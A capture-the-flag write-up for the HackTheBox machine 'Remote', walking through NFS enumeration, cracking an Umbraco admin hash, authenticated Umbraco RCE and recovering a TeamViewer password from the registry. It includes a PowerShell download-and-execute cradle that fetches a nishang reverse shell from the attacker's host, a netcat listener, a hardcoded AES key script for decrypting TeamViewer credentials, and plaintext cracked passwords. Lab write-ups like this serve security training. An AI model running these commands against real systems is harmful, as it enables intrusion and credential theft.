---
title: "Remote HackTheBox Writeup: NFS Credentials and Umbraco Exploitation"
description: >-
  Remote HackTheBox Easy Windows machine writeup covering Web Enumeration, NFS
  Enumeration - Showmount, Information Leakage, Abusing Umbraco Admin Panel,
  with practical enumeration, exploitation, footho
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - remote
  - web-enumeration
  - nfs-enumeration-showmount
  - information-leakage
  - abusing-umbraco-admin-panel
  - penetration-testing
  - privilege-escalation
---

# Remote

{% embed url="https://app.hackthebox.com/machines/234" %}

{% hint style="warning" %}
**Skills**:

* Web Enumeration
* NFS Enumeration - Showmount
* Information Leakage
* Abusing Umbraco Admin Panel
* Umbraco CMS - Remote Code Execution by authenticated administrators
* Obtaining the TeamViewer password from the system registers (AES128 - CBC) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1262).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1263).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**/ Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.180 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1264).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**/ Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1265).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p21,80,111,135,139,445,2049,5985,47001,49664,49665,49666,49667,49678,49679,49680 10.10.10.180 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1266).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1267).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file

<figure><img src="../../../.gitbook/assets/image (1269).png" alt="" width="563"><figcaption></figcaption></figure>

### Web (port 80):

```bash
whatweb http://remote.htb
```

<div align="center" data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1274).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (1270).png" alt=""><figcaption></figcaption></figure>

### SMB - port 445

List **SMB:**

```bash
crackmapexec smb 10.10.10.180
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1271).png" alt=""><figcaption></figcaption></figure></div>

### **SMB Client (null session) :**

```bash
smbclient -L 10.10.10.180 -N
```

<figure><img src="../../../.gitbook/assets/image (1272).png" alt=""><figcaption></figcaption></figure>

### FTP (21) anonymous

We have the ability to connect via FTP with the anonymous user, but we can neither list nor add files.

```bash
ftp 10.10.10.180

put test.txt
```

<figure><img src="../../../.gitbook/assets/image (1273).png" alt=""><figcaption></figcaption></figure>

## NFS Service (port 2049)

{% hint style="info" %}
The Network File System (NFS) is an OSI application level protocol. It is used to create file systems distributed in a local network, allowing different connected systems to access remote files as if they were local.
{% endhint %}

To list the files with `mount`:

```bash
showmount -e 10.10.10.180
```

We see a `/site_backups` that can be seen by everyone.

<figure><img src="../../../.gitbook/assets/image (1275).png" alt="" width="563"><figcaption></figcaption></figure>

To import this file, you have to create a directory and mount it on our machine as follows:

```bash
mkdir /mnt/mounted_files

mount -t nfs 10.10.10.180:/site_backups /mnt/mounted_files
```

<figure><img src="../../../.gitbook/assets/image (1276).png" alt=""><figcaption></figcaption></figure>

With `tree`, we will list all the folders in the frame to get an idea:

```
tree -L 2
```

We see a `.config` configuration and `sdf` folder from the Umbraco database (a CMS) of port 80.

<figure><img src="../../../.gitbook/assets/image (1278).png" alt=""><figcaption></figcaption></figure>

The `.conf` file contains nothing interesting, and the `umbraco.sdf` is a binary file.

<figure><img src="../../../.gitbook/assets/image (1279).png" alt=""><figcaption></figcaption></figure>

We will use `strings` to display the visible characters and put them in our directory for detailed analysis:

```bash
strings Umbraco.sdf > /home/jordan/Desktop/htb/remote/content/output
```

We find "admin" passwords and a "smith" user.

<figure><img src="../../../.gitbook/assets/image (1281).png" alt=""><figcaption></figcaption></figure>

### Password cracking:

Admin (hash): `b8be16afba8c314ad33d812f22a04991b90e2aaa`

{% embed url="https://crackstation.net/" %}

<figure><img src="../../../.gitbook/assets/image (1282).png" alt=""><figcaption></figcaption></figure>

Admin: `baconandcheese`

#### Since SMB is exposed, use CrackMapExec to authenticate and validate access

```bash
crackmapexec smb 10.10.10.180 -u 'smith' -p 'baconandcheese'
crackmapexec smb 10.10.10.180 -u 'administrator' -p 'baconandcheese'
```

#### aucun effet

<figure><img src="../../../.gitbook/assets/{9A568C00-E4DD-4EBF-B476-5DF9D0C1C44A}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability RCE (Umbraco CMS)

We find an administration panel and will try the admin user authentication:

`admin@htb.local:baconandcheese`

<figure><img src="../../../.gitbook/assets/{382433B0-312E-419C-A5C0-176F5F8BF31F}.png" alt=""><figcaption></figcaption></figure>

We have access.

<figure><img src="../../../.gitbook/assets/image (1283).png" alt=""><figcaption></figcaption></figure>

We will search `Searchsploit` for the vulnerabilities of this CMS and find an NCE script for Umbraco.

<figure><img src="../../../.gitbook/assets/image (1284).png" alt=""><figcaption></figcaption></figure>

`searchsploit -m aspx/webapps/46153.py`

We will change login, password and host settings in the script.

<figure><img src="../../../.gitbook/assets/image (1288).png" alt="" width="563"><figcaption></figcaption></figure>

**Check connectivity with ping:**/ We will execute this command for the server, and we will listen with tcpdump

```bash
/c ping 10.10.14.6

tcpdump -i tun0 icmp
```

<figure><img src="../../../.gitbook/assets/image (1290).png" alt=""><figcaption></figcaption></figure>

Once we see that we can execute commands, we will download the `PS.ps1` script to our team.

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1" %}

At the end of the script, we add the following line:

```bash
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.6 -Port 4444
```

<figure><img src="../../../.gitbook/assets/image (1291).png" alt="" width="563"><figcaption></figcaption></figure>

We will create a web server with the `PS.ps1` script:

```bash
python3 -m http.server 80
```

Then we will modify the command to point to our web server:

{% code fullWidth="true" %}
```
/c powershell IEX(New-Object Net.WebClient).downloadString(/'http://10.10.14.6/PS.ps1/')
```
{% endcode %}

Finally, we listen to port 4444:

```bash
rlwrap nc -nlvp 4444
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1292).png" alt=""><figcaption></figcaption></figure></div>

Access to `user.txt` file and finding that TeamViewer is installed

<figure><img src="../../../.gitbook/assets/image (1293).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

If you look at the tasks running, you can see TeamViewer version 7.

```powershell
tasklist /svc
```

<figure><img src="../../../.gitbook/assets/image (1255).png" alt=""><figcaption></figcaption></figure>

Searching the Metasploit scripts, we find one that can retrieve TeamViewer's password:

```powershell
locate teamviewer | grep metasploit
```

<figure><img src="../../../.gitbook/assets/image (1256).png" alt=""><figcaption></figcaption></figure>

When analyzing the script, you must first obtain the key (depending on the version) from the registry:

`HKLM/SOFTWARE/WOW6432Node/TeamViewer/Version7', 'Version`

Next, the security properties should be examined, especially the AES password:

```powershell
cd HKLM:SOFTWARE/WOW6432Node/TeamViewer//Version7

(Get-ItemProperty .).SecurityPasswordAES
```

<figure><img src="../../../.gitbook/assets/image (1257).png" alt=""><figcaption></figcaption></figure>

Put the following bytes into `ciphertext`:

`255,155,28,115,214,107,206,49,172,65,62,174,19,27,70,79,88,47,108,226,209,225,243,218,126,141,55,107,38,57,78,91`

### Script Python Automatisation:

Here is the script that automates the whole process:

```python
from itertools import product
from Crypto.Cipher import AES 
import Crypto.Cipher.AES

IV = b"/x01/x00/x01/x00/x67/x24/x4F/x43/x6E/x67/x62/xF2/x5E/xA8/xD7/x04"
key = b"/x06/x02/x00/x00/x00/xa4/x00/x00/x52/x53/x41/x31/x00/x04/x00/x00"


decipher = AES.new(key,AES.MODE_CBC,IV)
ciphertext = bytes([255,155,28,115,214,107,206,49,172,65,62,174,19,27,70,79,88,47,108,226,209,225,243,218,126,141,55,107,38,57,78,91])


plaintext = decipher.decrypt(ciphertext).decode()
print(plaintext)
```

<figure><img src="../../../.gitbook/assets/image (1258).png" alt=""><figcaption></figcaption></figure>

The password is `!R3m0te!`.

We will check with CrackMapExec if the password is correct for the user `Administrator`:

```bash
crackmapexec smb 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
```

<figure><img src="../../../.gitbook/assets/image (1259).png" alt=""><figcaption></figcaption></figure>

We connect with Evil-WinRM, as the remote Windows administration service is active on port 5985:

<pre class="language-bash"><code class="lang-bash"><strong>evil-winrm -i 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1260).png" alt=""><figcaption></figcaption></figure>

### Flag root Final :)

<figure><img src="../../../.gitbook/assets/image (1261).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{39DC4A55-52D4-4DB7-B206-C48C813FBAE9}.png" alt="" width="529"><figcaption></figcaption></figure>
